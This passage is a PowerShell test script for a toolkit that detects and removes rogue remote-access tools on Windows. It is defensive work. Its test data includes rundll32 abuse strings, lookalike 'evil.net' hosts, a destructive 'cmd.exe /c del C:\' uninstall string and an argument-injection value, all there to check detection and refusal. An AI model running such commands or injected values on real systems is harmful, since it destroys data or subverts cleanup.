# Lightweight tests (no Pester dependency). Run: pwsh -File tests\Run-Tests.ps1
$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $PSScriptRoot
$fail = 0
function Assert-Equal($Actual, $Expected, $Name) {
    if ("$Actual" -ceq "$Expected") { Write-Host "PASS  $Name" -ForegroundColor Green }
    else { Write-Host "FAIL  $Name`n      expected: $Expected`n      actual:   $Actual" -ForegroundColor Red; $script:fail++ }
}

# 1. Every script parses
foreach ($f in Get-ChildItem $root -Recurse -Include *.ps1, *.psm1) {
    $tok = $null; $err = $null
    [void][System.Management.Automation.Language.Parser]::ParseFile($f.FullName, [ref]$tok, [ref]$err)
    Assert-Equal $err.Count 0 "parses: $($f.Name)"
}

# 2. Config is valid JSON
foreach ($f in Get-ChildItem (Join-Path $root 'config') -Filter *.json) {
    $ok = $true; try { Get-Content -Raw $f.FullName | ConvertFrom-Json | Out-Null } catch { $ok = $false }
    Assert-Equal $ok $true "valid json: $($f.Name)"
}

Import-Module (Join-Path $root 'lib\RMMToolkit.Common.psm1') -Force -DisableNameChecking

# 3. ScreenConnect command line parsing
$cl = '"C:\Program Files (x86)\ScreenConnect Client (1a2b3c4d5e6f7a8b)\ScreenConnect.ClientService.exe" "?e=Access&y=Guest&h=instance-abc123-relay.screenconnect.com&p=443&s=0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0&k=BgIAAACkAABSU0ExAAgAAAEAAQD1234567890abcdef&c=Paperless%20Post&c=&c=&t="'
$r = ConvertFrom-ScreenConnectCommandLine -CommandLine $cl
Assert-Equal $r.ClientId     '1a2b3c4d5e6f7a8b'                         'client id'
Assert-Equal $r.SessionType  'Access'                                   'e= session type'
Assert-Equal $r.ClientType   'Guest'                                    'y= client type'
Assert-Equal $r.CallbackHost 'instance-abc123-relay.screenconnect.com'  'h= host'
Assert-Equal $r.CallbackPort '443'                                      'p= port'
Assert-Equal $r.SessionId    '0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0'     's= session'
Assert-Equal ($r.CustomProperties -join '|') 'Paperless Post'           'c= custom props (url-decoded, empties dropped)'
Assert-Equal $r.InstallFolder 'C:\Program Files (x86)\ScreenConnect Client (1a2b3c4d5e6f7a8b)' 'install folder'

$r2 = ConvertFrom-ScreenConnectCommandLine -CommandLine 'C:\x\ScreenConnect.ClientService.exe ?h=1.2.3.4&p=8041&e=Support&s=abc'
Assert-Equal $r2.CallbackHost '1.2.3.4' 'unquoted cmdline host'
Assert-Equal $r2.CallbackPort '8041'    'unquoted cmdline port'
Assert-Equal $r2.ClientId     ''        'no client id when folder name absent'

$r3 = ConvertFrom-ScreenConnectCommandLine -CommandLine ''
Assert-Equal $r3.CallbackHost '' 'empty input is safe'

# 4. Packed GUID conversion (MSI Installer\Products)
Assert-Equal (ConvertFrom-PackedGuid '1EE0D8A6A0C3B3E4D9B0E0C0F0A0B0C0') '{6A8D0EE1-3C0A-4E3B-9D0B-0E0C0F0A0B0C}' 'packed guid -> product code'
Assert-Equal (ConvertFrom-PackedGuid 'nothex') '' 'invalid packed guid -> null'

# 5. Vendor matching
$sig = (Import-ToolkitConfig -ConfigDir (Join-Path $root 'config')).Signatures
Assert-Equal (Find-RmmVendor -Signatures $sig -Text 'ScreenConnect Client (abc)' -Field services).key 'screenconnect' 'match screenconnect service'
Assert-Equal (Find-RmmVendor -Signatures $sig -Text 'AnyDesk.exe' -Field processes).key 'anydesk' 'match anydesk process'
Assert-Equal (Find-RmmVendor -Signatures $sig -Text 'Google Chrome' -Field any) '' 'no false match on chrome'

# 6. Broken config stops the run instead of silently disabling detections
$bad = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-badcfg-$PID"
New-Item -ItemType Directory -Path $bad -Force | Out-Null
Copy-Item (Join-Path $root 'config\rmm-signatures.json') $bad
'{ "knownBadHosts": [ "x", ], }' | Set-Content (Join-Path $bad 'ioc-watchlist.json')
$threw = $false; try { Import-ToolkitConfig -ConfigDir $bad | Out-Null } catch { $threw = $true }
Remove-Item $bad -Recurse -Force
Assert-Equal $threw $true 'broken config throws'

# 7. Trusted hosts: exact or wildcard only; known-bad: regex
Assert-Equal (Test-HostListed 'relay.mymsp.com' @('relay.mymsp.com') -Trusted)          $true  'trusted exact'
Assert-Equal (Test-HostListed 'RELAY.mymsp.com' @('relay.mymsp.com') -Trusted)          $true  'trusted case-insensitive'
Assert-Equal (Test-HostListed 'relay.mymsp.com.evil.net' @('relay.mymsp.com') -Trusted) $false 'trusted rejects lookalike suffix'
Assert-Equal (Test-HostListed 'relay1mymsp.com' @('relay.mymsp.com') -Trusted)          $false 'trusted rejects dot-as-wildcard'
Assert-Equal (Test-HostListed 'eu.mymsp.com' @('*.mymsp.com') -Trusted)                 $true  'trusted wildcard'
Assert-Equal (Test-HostListed 'mymsp.com.evil.net' @('*.mymsp.com') -Trusted)           $false 'trusted wildcard rejects lookalike'
Assert-Equal (Test-HostListed 'x.evil.net' @($null, '') -Trusted)                       $false 'empty trusted list entries never match'
Assert-Equal (Test-HostListed 'abc-relay.evil.net' @('relay\.evil\.net$'))              $true  'known-bad regex'
Assert-Equal (Test-HostListed '' @('.*'))                                               $false 'no host never listed'

# 8b. Suspicious command patterns: built-in rundll32 tasks are not flagged, abuse is
$susp = @((Import-ToolkitConfig -ConfigDir (Join-Path $root 'config')).Watchlist.suspiciousCommandPatterns)
Assert-Equal (Test-PatternMatch '%windir%\system32\rundll32.exe %windir%\system32\PcaSvc.dll,PcaPatchSdbTask' $susp) $false 'built-in rundll32 task not suspicious'
Assert-Equal (Test-PatternMatch 'rundll32.exe C:\Users\bob\AppData\Roaming\x.dll,Start' $susp)                     $true  'rundll32 from user profile suspicious'
Assert-Equal (Test-PatternMatch 'rundll32.exe payload.dll,#1' $susp)                                               $true  'rundll32 ordinal suspicious'
# Kept in a data file: as a literal in this script it makes Windows' antimalware scan (AMSI) refuse to load the tests
Assert-Equal (Test-PatternMatch (Get-Content (Join-Path $PSScriptRoot 'samples\clickfix-command.txt') -TotalCount 1) $susp) $true 'ClickFix one-liner suspicious'

# 8. Cleanup scope
Assert-Equal (Test-InScope 'ScreenConnect Client (1a2b)' @('1a2b'))       $true  'in scope'
Assert-Equal (Test-InScope 'ScreenConnect Client (9f9f)' @('1a2b'))       $false 'out of scope'
Assert-Equal (Test-InScope 'ScreenConnect Client (1a2b3c)' @('1a2b'))     $false 'id prefix is not in scope'
Assert-Equal (Test-InScope 'anything' @())                                $true  'no ids = everything in scope'

# 9. Verification: items of intentionally-kept instances don't fail the check
$msp = [pscustomobject]@{ ClientId = 'aaaa1111'; InstallFolder = 'C:\Program Files (x86)\ScreenConnect Client (aaaa1111)' }
$state = [pscustomobject]@{
    Instances = @([pscustomobject]@{ ServiceName = 'ScreenConnect Client (aaaa1111)'; ClientId = 'aaaa1111' })
    OtherServices = @()
    Processes = @([pscustomobject]@{ Name = 'ScreenConnect.ClientService.exe'; ProcessId = 812; ExecutablePath = "$($msp.InstallFolder)\ScreenConnect.ClientService.exe" })
    Uninstall = @([pscustomobject]@{ DisplayName = 'ScreenConnect Client (aaaa1111)'; SystemComponent = $false },
                  [pscustomobject]@{ DisplayName = 'ScreenConnect Client (bbbb2222)'; SystemComponent = $true })
    Msi = @(); Tasks = @(); RunKeys = @(); Startup = @()
    Folders = @('C:\ProgramData\ScreenConnect', 'C:\Users\bob\AppData\Local\ScreenConnect Client (bbbb2222)')
    SystemDlls = @('C:\Windows\System32\ScreenConnect.WindowsAuthenticationPackage.dll'); LsaScreenConnect = @()
}
$rem = Write-VerificationReport $state 'test' @($msp) 6> $null
Assert-Equal ($rem -join '|') 'Installed entry: ScreenConnect Client (bbbb2222) (hidden)|Folder: C:\Users\bob\AppData\Local\ScreenConnect Client (bbbb2222)' 'verify: only attacker leftovers remain'
$rem = Write-VerificationReport $state 'test' 6> $null
Assert-Equal $rem.Count 7 'verify: without survivors everything remains'

# Another client that was not to be removed can't fail the check either: doing it again would never help
$rem = Write-VerificationReport $state 'test' @($msp) -Targets 'cccc3333' 6> $null
Assert-Equal @($rem).Count 0 'verify: leftovers of a client nobody asked to remove are no failure'
$state.LsaScreenConnect = @('C:\Program Files (x86)\ScreenConnect Client (cccc3333)\ScreenConnect.WindowsAuthenticationPackage.dll', "$($msp.InstallFolder)\ScreenConnect.WindowsAuthenticationPackage.dll")
$rem = Write-VerificationReport $state 'test' @($msp) -Targets 'cccc3333' 6> $null
Assert-Equal ($rem -join '|') 'Windows sign-in entry: C:\Program Files (x86)\ScreenConnect Client (cccc3333)\ScreenConnect.WindowsAuthenticationPackage.dll' 'verify: the sign-in entry of a removed client counts although another client stays'

# 9b. Which sign-in entries go. They are full paths in the registry; two clients of one version leave one behind.
$entry = { param($id) "C:\Program Files (x86)\ScreenConnect Client ($id)\ScreenConnect.WindowsAuthenticationPackage.dll" }
$list = 'msv1_0', (& $entry 'aaaa1111'), (& $entry 'bbbb2222'), (& $entry 'cccc3333'), 'ScreenConnect.WindowsAuthenticationPackage'
$pick = { param($ids, $stay, $there = $true) @(Select-ScreenConnectLsaEntries -Entries $list -ClientIds $ids -Survivors $stay -FileExists { $there }.GetNewClosure() | ForEach-Object { if ($_ -match '\(([a-d]{4})') { $Matches[1] } else { 'name' } }) -join ',' }
Assert-Equal (& $pick @('bbbb2222') @()) 'aaaa,bbbb,cccc,name' 'lsa: no client stays, so every entry goes'
Assert-Equal (& $pick @('bbbb2222') @($msp)) 'bbbb' 'lsa: only that of the removed client while another stays'
Assert-Equal (& $pick @('bbbb2222') @($msp) $false) 'bbbb,cccc' 'lsa: and one whose file is gone, but never that of a client that stays'
Assert-Equal @(Select-ScreenConnectLsaEntries -Entries 'msv1_0', 'C:\Program Files (x86)\Helper (dddd4444)\Helper.WindowsAuthenticationPackage.dll', 'C:\Other (12345678)\x.dll' -ClientIds 'dddd4444').Count 1 'lsa: a renamed client is known by its ID, others are left alone'
Assert-Equal (Format-Few 'a', 'b', 'c', '' 2) 'a; b and 1 more' 'text: a few and how many more'

# 10. result.json round-trips with every field the GUI reads
$tmp = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-result-$PID"
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
$inst = @([pscustomobject]@{ ClientId = 'aaaa1111'; CallbackHost = 'relay.mymsp.com'; CallbackPort = '443'; SessionType = 'Access' })
$conn = @([pscustomobject]@{ OwningProcess = 812; RemoteAddress = '1.2.3.4'; RemotePort = 443; State = 'Established' })
Write-ToolkitResult -Folder $tmp -Tool Triage -ExitCode 2 -Verdict Red -Instances $inst -TrustedHosts @('relay.mymsp.com') -Connections $conn `
    -Findings @([pscustomobject]@{ Severity = 'High'; Category = 'ScreenConnect'; Title = 't'; Detail = 'x' }) -NextStep 'n' -NextAction DryRun -SummaryPath 's'
$j = Get-Content -Raw (Join-Path $tmp 'result.json') | ConvertFrom-Json
Remove-Item $tmp -Recurse -Force
Assert-Equal ($null -eq $j.Findings[0].Fix) $true 'result: a finding without a fix says null'
Assert-Equal (($j.PSObject.Properties.Name) -join ',') 'Tool,Computer,Time,Version,ExitCode,Verdict,DryRun,Targets,Instances,Tools,Sessions,Connections,Findings,Timeline,Story,Blockable,Since,Days,Parts,NextStep,NextAction,About,Seconds,SummaryPath' 'result: all fields'
Assert-Equal "$($j.Instances[0].ClientId) $($j.Instances[0].Trusted)" 'aaaa1111 True' 'result: single instance stays an array, trusted flag'
Assert-Equal "$($j.Connections[0].Remote) $($j.Connections[0].State)" '1.2.3.4:443 Established' 'result: connection'
Assert-Equal "$($j.Verdict) $($j.NextAction) $($j.ExitCode)" 'Red DryRun 2' 'result: verdict/next/exit'

# 11. The one-click job: what it remembers, and what it does next by itself
Import-Module (Join-Path $root 'lib/RMMToolkit.OneClick.psm1') -Force -DisableNameChecking
$o11 = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-11-$([guid]::NewGuid().ToString('N'))"
Assert-Equal ([bool](Get-OneClickJob -OutputRoot $o11)) $false 'job: none yet'
$j11 = New-OneClickJob -Keys 'sc:a', 'anydesk', 'fix:1' -Kept 'teamviewer'; $j11.Tries = 1; Save-OneClickJob -OutputRoot $o11 -Job $j11
$k11 = Get-OneClickJob -OutputRoot $o11
Assert-Equal "$($k11.Keys -join ',')|$($k11.Kept -join ',')|$($k11.Tries)|$($k11.Done)|$([datetime]$k11.Time -eq [datetime]$j11.Time)" 'sc:a,anydesk,fix:1|teamviewer|1|False|True' 'job: comes back after a restart as it was'
Assert-Equal ([bool](Get-OneClickJob -OutputRoot $o11 -Now (Get-Date).AddDays(8))) $false 'job: a week later it no longer counts'
$one11 = New-OneClickJob -Keys 'anydesk'; Save-OneClickJob -OutputRoot $o11 -Job $one11; Assert-Equal "$(@((Get-OneClickJob -OutputRoot $o11).Keys).Count) $(@((Get-OneClickJob -OutputRoot $o11).Kept).Count)" '1 0' 'job: a single item stays a list, none stays none'
'{ "Computer": "ELSEWHERE", "Time": "2026-01-01", "Keys": [ "x" ] }' | Set-Content "$o11/one-click.json"; Assert-Equal ([bool](Get-OneClickJob -OutputRoot $o11 -Now ([datetime]'2026-01-02'))) $false 'job: not the one of another PC'
'half a fi' | Set-Content "$o11/one-click.json"; Assert-Equal ([bool](Get-OneClickJob -OutputRoot $o11)) $false 'job: a damaged file is no job'
Save-OneClickJob -OutputRoot $o11 -Job (New-OneClickJob -Keys 'anydesk', 'x -OutputRoot C:\', 'fix:1'); Assert-Equal "$((Get-OneClickJob -OutputRoot $o11).Keys)" 'anydesk fix:1' 'job: a name that would change the command is left out'
if ($env:OS -eq 'Windows_NT' -and (Test-IsAdmin)) {
    Assert-Equal "$(Test-AdminOnly "$o11/one-click.json")" 'True' 'job: only administrators can write its file'
    & icacls.exe "$o11\one-click.json" /grant '*S-1-5-32-545:M' | Out-Null; Assert-Equal ([bool](Get-OneClickJob -OutputRoot $o11)) $false 'job: not used when others can change it'
    Save-OneClickJob -OutputRoot $o11 -Job $one11; & icacls.exe "$o11\one-click.json" /setowner '*S-1-5-19' | Out-Null; Assert-Equal ([bool](Get-OneClickJob -OutputRoot $o11)) $false 'job: not used when somebody else wrote it'
}
Remove-Item -LiteralPath $o11 -Recurse -Force
Assert-Equal "$(Get-KeptKeys -Picked @{ anydesk = $true; vnc = $false; 'fix:1' = $true } -Unticked 'anydesk', 'vnc', 'new')|$(@(Get-KeptKeys -Picked @{} -Unticked @()).Count)" 'anydesk|0' 'job: only what was ticked and then unticked stays unticked'
$own11 = { param($trusted, $state, $tool) (Get-OwnConnection ([pscustomobject]@{ Instances = @([pscustomobject]@{ Id = 'a'; Trusted = $trusted })
    Tools = @([pscustomobject]@{ Key = 'logmeinrescue'; Name = 'LogMeIn Rescue'; Trusted = $false }, [pscustomobject]@{ Key = 'anydesk'; Name = 'AnyDesk'; Trusted = $false })
    Connections = @([pscustomobject]@{ Tool = $tool; State = $state }) })) -join ',' }
$sc11 = @((Get-Content -Raw -Encoding UTF8 (Join-Path $root 'config/rmm-signatures.json') | ConvertFrom-Json).vendors | Where-Object { $_.key -eq 'screenconnect' })[0].name
Assert-Equal "$(& $own11 $true 'Established' $sc11)|$(& $own11 $false 'Established' $sc11)|$(& $own11 $true 'Listen' $sc11)|$(& $own11 $true 'Established' 'LogMeIn Rescue')|$(& $own11 $true 'Established' 'AnyDesk')" 'ScreenConnect|||LogMeIn Rescue|' 'job: knows when going offline would cut off the technician'
$move = { param($action, $job = @{}, $online = $null, $keys = @('anydesk'), $scan = -5) $j = New-OneClickJob -Keys $keys; foreach ($k in $job.Keys) { $j.$k = $job[$k] }; Get-JobMove -Job $j -Guide ([pscustomobject]@{ Action = $action }) -LastScan (Get-Date).AddMinutes($scan) -Online $online }
Assert-Equal "$(& $move 'Network') $(& $move 'Network' @{ Cuts = 2 }) $(& $move 'Cleanup')" 'Offline Wait Cleanup' 'job: goes offline by itself, and waits for a hand when that did not work'
Assert-Equal "$(& $move 'Network' @{ Cuts = 3 }) $(& $move 'Verify' @{ Cuts = 3 } 'Ethernet')" 'Wait Verify' 'job: refused over Remote Desktop, it does not try again'
Assert-Equal "$(& $move 'Restart') $(& $move 'Restart' @{ NoRestart = $true }) $(& $move 'Restart' @{ Tries = 2 })" 'Wait Verify Verify' 'job: the restart is the technician''s decision, and asked for once'
Assert-Equal "$(& $move 'Verify') $(& $move 'Verify' @{ Cuts = 1 } 'Wi-Fi') $(& $move 'Verify' @{ Cuts = 3 } 'Wi-Fi') $(& $move 'Verify' @{} 'Wi-Fi' @('fix:1'))" 'Verify Offline Verify Verify' 'job: offline again when the restart brought Wi-Fi back, but not for settings'
Assert-Equal "$(& $move 'Cleanup' @{ Tries = 1 }) $(& $move 'Cleanup' @{ Tries = 2 }) $(& $move 'Network' @{ Tries = 2 } 'Wi-Fi') $(& $move 'Verify' @{ Checks = 3 }) $(& $move 'Restart' @{ Tries = 2; Checks = 3 }) $(& $move 'Scan')" 'Cleanup Scan Scan Scan Scan Scan' 'job: tries twice, then the scan shows what is left'
Assert-Equal "$(& $move 'Summary' @{} $null @('anydesk') 1) $(& $move 'Job' @{} 'Wi-Fi' @('anydesk') 1)" 'End End' 'job: a scan from after the start ends it'
# Whatever the steps say, the job comes to an end
$bad11 = foreach ($sees in @(@('Network'), @('Cleanup'), @('Restart', 'Verify'), @('Cleanup', 'Restart', 'Verify'), @('Network', 'Cleanup', 'Verify'))) {
    $j = New-OneClickJob -Keys 'anydesk'; $j.NoRestart = $true; $n = 0; do { $m = Get-JobMove -Job $j -Guide ([pscustomobject]@{ Action = $sees[$n % $sees.Count] }) -LastScan (Get-Date).AddHours(-1) -Online 'Wi-Fi'; $c = @{ Offline = 'Cuts'; Cleanup = 'Tries'; Verify = 'Checks' }[$m]; if ($c) { $j.$c++ }; $n++ } while ($m -notin 'Scan', 'Wait' -and $n -lt 40); if ($n -ge 40) { $sees -join '+' }
}
Assert-Equal "$bad11" '' 'job: never goes round in circles'

# 12. What a startup entry really runs
Assert-Equal (Get-CommandTargetPath '"C:\Users\bob\AppData\Roaming\x y\a.exe" --min') 'C:\Users\bob\AppData\Roaming\x y\a.exe' 'target: quoted path with spaces'
Assert-Equal (Get-CommandTargetPath 'C:\Program Files\App\app.exe -x') 'C:\Program Files\App\app.exe' 'target: unquoted path with spaces'
Assert-Equal (Get-CommandTargetPath 'powershell.exe -File C:\Users\bob\AppData\up date.ps1') 'C:\Users\bob\AppData\up date.ps1' 'target: script handed to powershell'
Assert-Equal (Get-CommandTargetPath 'C:\Windows\system32\rundll32.exe C:\ProgramData\x.dll,Run') 'C:\ProgramData\x.dll' 'target: DLL handed to rundll32'
Assert-Equal (Get-CommandTargetPath 'C:\Windows\System32\cmd.exe /c echo hi') 'C:\Windows\System32\cmd.exe' 'target: inline command stays the host'
Assert-Equal (Get-CommandTargetPath '') '' 'target: empty is safe'

# 13. Startup rating
$since = (Get-Date).AddDays(-14); $old = (Get-Date).AddDays(-200); $new = (Get-Date).AddDays(-1)
$rate = { param($p, $c, $s) (Get-AutostartRating -Path $p -Created $c -SignatureStatus $s -Since $since).Severity }
Assert-Equal (& $rate 'C:\Users\bob\AppData\Roaming\x\x.exe' $new 'NotSigned') 'Medium' 'rating: new unsigned in AppData'
Assert-Equal (& $rate 'C:\Users\bob\AppData\Roaming\x\x.exe' $old 'NotSigned') 'Medium' 'rating: old unsigned in AppData'
Assert-Equal (& $rate 'C:\Users\bob\AppData\Local\Discord\Update.exe' $old 'Valid') '' 'rating: old signed app is quiet'
Assert-Equal (& $rate 'C:\Users\bob\AppData\Local\New\n.exe' $new 'Valid') 'Low' 'rating: new signed is shown, not alarming'
Assert-Equal (& $rate 'C:\Program Files\Old\o.exe' $old 'NotSigned') '' 'rating: old unsigned in Program Files is quiet'
Assert-Equal (& $rate 'C:\Windows\System32\svchost.exe' $new 'Valid') '' 'rating: Windows update of a signed file is quiet'
Assert-Equal (& $rate 'C:\Windows\Temp\t.exe' $old 'NotSigned') 'Medium' 'rating: Windows\Temp is user-writable'

# 14. Network triggers and logon takeover
Assert-Equal (Test-NetworkEventTrigger '<Select Path="Microsoft-Windows-NetworkProfile/Operational">*[System[EventID=10000]]</Select>') $true 'network trigger: NetworkProfile event'
Assert-Equal (Test-NetworkEventTrigger '<Select Path="Application">*</Select>') $false 'network trigger: other event'
Assert-Equal (Test-WinlogonValue 'Shell' 'explorer.exe') $true 'winlogon: default shell ok'
Assert-Equal (Test-WinlogonValue 'Shell' 'explorer.exe, other.exe') $false 'winlogon: extra shell flagged'
Assert-Equal (Test-WinlogonValue 'Userinit' 'C:\Windows\system32\userinit.exe,') $true 'winlogon: default userinit ok'
Assert-Equal (Test-WinlogonValue 'Userinit' 'userinit.exe,other.exe') $false 'winlogon: extra userinit flagged'

# 15. Screen blockers and sensitive names
$wl = (Import-ToolkitConfig -ConfigDir (Join-Path $root 'config')).Watchlist
Assert-Equal (Test-PatternMatch '"C:\Program Files\Google\Chrome\Application\chrome.exe" --kiosk https://x.test/update' @($wl.screenBlockerPatterns)) $true 'blocker: chrome kiosk'
Assert-Equal (Test-PatternMatch '"C:\Program Files\Google\Chrome\Application\chrome.exe" --profile-directory=Default' @($wl.screenBlockerPatterns)) $false 'blocker: normal chrome'
Assert-Equal (Test-PatternMatch 'chrome.exe --app-id=abcdef' @($wl.screenBlockerPatterns)) $false 'blocker: installed web app is not flagged'
Assert-Equal (Test-PatternMatch 'Bank of X statement.pdf' @($wl.sensitiveFileNames)) $true 'sensitive: bank statement'
Assert-Equal (Test-PatternMatch 'vacation photos' @($wl.sensitiveFileNames)) $false 'sensitive: ordinary name'


# ===========================================================================
# Version 2: other remote tools, removal rules, guided steps
# ===========================================================================
foreach ($m in 'Settings', 'Tools', 'Traces', 'Removal', 'Report') { Import-Module (Join-Path $root "lib\RMMToolkit.$m.psm1") -Force -DisableNameChecking }
$cfg = Import-ToolkitConfig -ConfigDir (Join-Path $root 'config')
$recent = (Get-Date).AddDays(-1); $long = (Get-Date).AddDays(-900)
function New-Id($Signer, $Product, $Created) { [pscustomobject]@{ Path = ''; Created = $Created; Size = 1; Product = $Product; Description = $Product; OriginalName = ''; Company = ''; Signer = $Signer } }

# 16. Signatures: real names of each tool are recognised, everyday software is not
$is = { param($field, $text) $v = Find-RmmVendor -Signatures $cfg.Index -Text @($text) -Field $field; if ($v) { $v.key } }
Assert-Equal (& $is services 'TeamViewer') 'teamviewer' 'signature: TeamViewer service'
Assert-Equal (& $is services 'AteraAgent') 'atera' 'signature: Atera service'
Assert-Equal (& $is services 'Mesh Agent') 'meshagent' 'signature: MeshAgent service'
foreach ($x in 'Spooler', 'WinDefend', 'gupdate', 'AdobeARMservice', 'Steam Client Service', 'LanmanServer', 'NVDisplay.ContainerLocalSystem') { Assert-Equal (& $is services $x) '' "signature: $x is not a remote tool" }
foreach ($x in 'Google Chrome', 'Microsoft Teams', 'Adobe Acrobat (64-bit)', 'Zoom Workplace', 'Dropbox', '7-Zip 24.08 (x64)', 'Windows Driver Package - Intel', 'HP Support Assistant', 'Logitech Options') { Assert-Equal (& $is names $x) '' "signature: $x is not a remote tool" }
Assert-Equal (@($cfg.Signatures.vendors | Group-Object key | Where-Object Count -gt 1).Count) 0 'signature: keys are unique'

# 17. What a file is, even under another name
$ids = @{ 'C:\Users\b\Downloads\Invitation.exe' = New-Id 'AnyDesk Software GmbH' 'AnyDesk' $recent; 'C:\Program Files\App\client32.exe' = New-Id 'Foo Inc' 'Foo' $long }
$look = { param($p) $ids[$p] }
$v = Get-ProgramVendor -Path 'C:\Users\b\Downloads\Invitation.exe' -Index $cfg.Index -Identity $look
Assert-Equal "$($v.Vendor.key) $($v.Renamed)" 'anydesk True' 'identity: renamed AnyDesk is recognised by its signature'
Assert-Equal ([bool](Get-ProgramVendor -Path 'C:\Program Files\App\client32.exe' -Index $cfg.Index -Identity $look)) $false 'identity: same file name from another maker is not a hit'
$snap = [pscustomobject]@{
    Services = @([pscustomobject]@{ Name = 'TeamViewer'; DisplayName = 'TeamViewer'; PathName = '"C:\Program Files\TeamViewer\TeamViewer_Service.exe"'; State = 'Running'; StartMode = 'Auto'; ProcessId = 9 })
    Processes = @([pscustomobject]@{ ProcessId = 5; Name = 'Invitation.exe'; ExecutablePath = 'C:\Users\b\Downloads\Invitation.exe'; CommandLine = '' }, [pscustomobject]@{ ProcessId = 6; Name = 'client32.exe'; ExecutablePath = 'C:\Program Files\App\client32.exe'; CommandLine = '' })
    Uninstall = @(); Msi = @(); Tasks = @(); RunKeys = @(); Startup = @(); Files = @()
    Connections = @([pscustomobject]@{ OwningProcess = 5; RemoteAddress = '1.2.3.4'; RemotePort = 443; State = 'Established' }) }
$tools = @(Resolve-RemoteTools -Snapshot $snap -Index $cfg.Index -Catalog $cfg.Catalog -Identity $look -TrustedTools @('teamviewer'))
Assert-Equal ((@($tools | ForEach-Object { $_.Key }) | Sort-Object) -join ',') 'anydesk,teamviewer' 'tools: exactly the two real ones'
$ad = $tools | Where-Object Key -eq 'anydesk'; $tv = $tools | Where-Object Key -eq 'teamviewer'
Assert-Equal "$($ad.Running) $($ad.Renamed) $($ad.Connections.Count)" 'True True 1' 'tools: running, renamed, connection attached'
$w = @{ Since = (Get-Date).AddDays(-14) }
Assert-Equal (Get-ToolRating $ad @w).Severity 'High' 'rating: renamed tool is High'
Assert-Equal (Get-ToolRating $tv @w).Severity 'Info' 'rating: a tool on your trusted list is Info'
$tv.Trusted = $false
Assert-Equal (Get-ToolRating $tv @w).Severity 'Medium' 'rating: a plain running tool is a question, not an alarm'

# 18. Downloads
$dl = { param($n, $signed, $tool, $ren) (Get-DownloadRating -Name $n -Signed $signed -ToolName $tool -Renamed $ren -LureNames @($cfg.Watchlist.lureFileNames)).Severity }
Assert-Equal (& $dl 'Party_Invitation.exe' $true 'AnyDesk' $true) 'High' 'download: a remote tool dressed up as an invitation'
Assert-Equal ((& $dl 'ChromeSetup.exe' $true '' $false) -in 'High', 'Medium') $false 'download: ordinary signed installer is quiet'
Assert-Equal ((& $dl 'support-update.exe' $true '' $false) -in 'High', 'Medium') $false 'download: everyday words alone are quiet'

# 19. Folder safety: only the tool's own folder, directly inside a known place
$par = 'C:\Program Files', 'C:\ProgramData', 'C:\Users\b\AppData\Local'
$ok = { param($p) Test-ToolFolderMatch -Path $p -Rules @('AnyDesk', 'AnyDesk-*') -Parents $par -WinDir 'C:\Windows' }
Assert-Equal (& $ok 'C:\ProgramData\AnyDesk') $true 'folder: own folder may go'
foreach ($x in 'C:\ProgramData', 'C:\Program Files', 'C:\', 'C:\Users\b', 'C:\Users\b\Documents\AnyDesk', 'C:\ProgramData\AnyDesk\..\Microsoft', 'C:\Program Files\AnyDeskTools', 'C:\Windows\AnyDesk', 'C:\Program Files\*') { Assert-Equal (& $ok $x) $false "folder: $x stays" }
foreach ($x in '*', 'a*', '..\x', 'C:\x', 'Microsoft', '') { Assert-Equal ([bool](Test-CleanupFolderRule $x)) $false "folder rule '$x' is refused" }
foreach ($v in $cfg.Signatures.vendors) { foreach ($x in @(Get-Prop $v 'folders')) { if ($x -and -not (Test-CleanupFolderRule $x)) { Assert-Equal $x '' "folder rule of $($v.name)" } } }

# 20. Uninstallers: Windows Installer, protected folder, or by hand
$plan = { param($u, $q) Get-UninstallPlan -Entry ([pscustomobject]@{ DisplayName = 'x'; KeyName = 'x'; UninstallString = $u; QuietUninstall = $q; InstallLocation = ''; WindowsInstaller = $false; Publisher = '' }) -SilentArgs '/S' }
Assert-Equal (& $plan 'MsiExec.exe /I{11111111-2222-3333-4444-555555555555}' '').Method 'Msi' 'uninstall: Windows Installer product'
Assert-Equal (& $plan 'C:\Users\b\AppData\Local\Temp\evil.exe /S' '').Method 'Manual' 'uninstall: program in a user folder is never run'
Assert-Equal (& $plan 'cmd.exe /c del C:\' '').Method 'Manual' 'uninstall: a command shell is never run'

$own = { param($u, $dirs) Get-UninstallPlan -Entry ([pscustomobject]@{ DisplayName = 'x'; KeyName = 'NoMachine_is1'; UninstallString = $u; QuietUninstall = '' }) -ToolFolders $dirs }
$p = & $own '"C:\ProgramData\NoMachine\var\uninstall\unins000.exe"' 'C:\ProgramData\NoMachine'
Assert-Equal "$($p.Method) $($p.Copy)" 'Exe True' 'uninstall: Inno Setup in the tool''s own ProgramData folder runs from a protected copy'
Assert-Equal (& $own '"C:\ProgramData\Other\unins000.exe"' 'C:\ProgramData\NoMachine').Method 'Manual' 'uninstall: not from someone else''s ProgramData folder'
Assert-Equal (& $own '"C:\Users\b\AppData\Local\NoMachine\unins000.exe"' 'C:\Users\b\AppData\Local\NoMachine').Method 'Manual' 'uninstall: not from a folder the user can write to'
$trust = { param($status, $made, $in, $file = 'C:\Program Files\T\unins000.exe') Test-UninstallerTrusted -File $file -SignatureStatus $status -MadeByKey $made -ToolKey 'tigervnc' -InToolFolder $in -Signer 'X' }
Assert-Equal (& $trust 'Valid' 'tigervnc' $false) '' 'uninstaller: signed by its maker'
Assert-Equal ((& $trust 'Valid' 'anydesk' $true) -match 'someone else') $true 'uninstaller: signed by another maker is not run'
Assert-Equal ((& $trust 'Valid' '' $true) -match 'someone else') $true 'uninstaller: signed by a stranger is not run'
Assert-Equal (& $trust 'NotSigned' '' $true) '' 'uninstaller: unsigned stock uninstaller in the tool''s own folder'
Assert-Equal ([bool](& $trust 'NotSigned' '' $false)) $true 'uninstaller: unsigned elsewhere is not run'
Assert-Equal ([bool](& $trust 'NotSigned' '' $true 'C:\Program Files\T\remove-me.exe')) $true 'uninstaller: unsigned program with another name is not run'
Assert-Equal ([bool](& $trust 'HashMismatch' 'tigervnc' $true)) $true 'uninstaller: damaged signature is never run'

# 20b. Traces: whose they are
$g = '{97E1814E-5601-41C8-9971-10C319EF61CC}'
$tr = @(
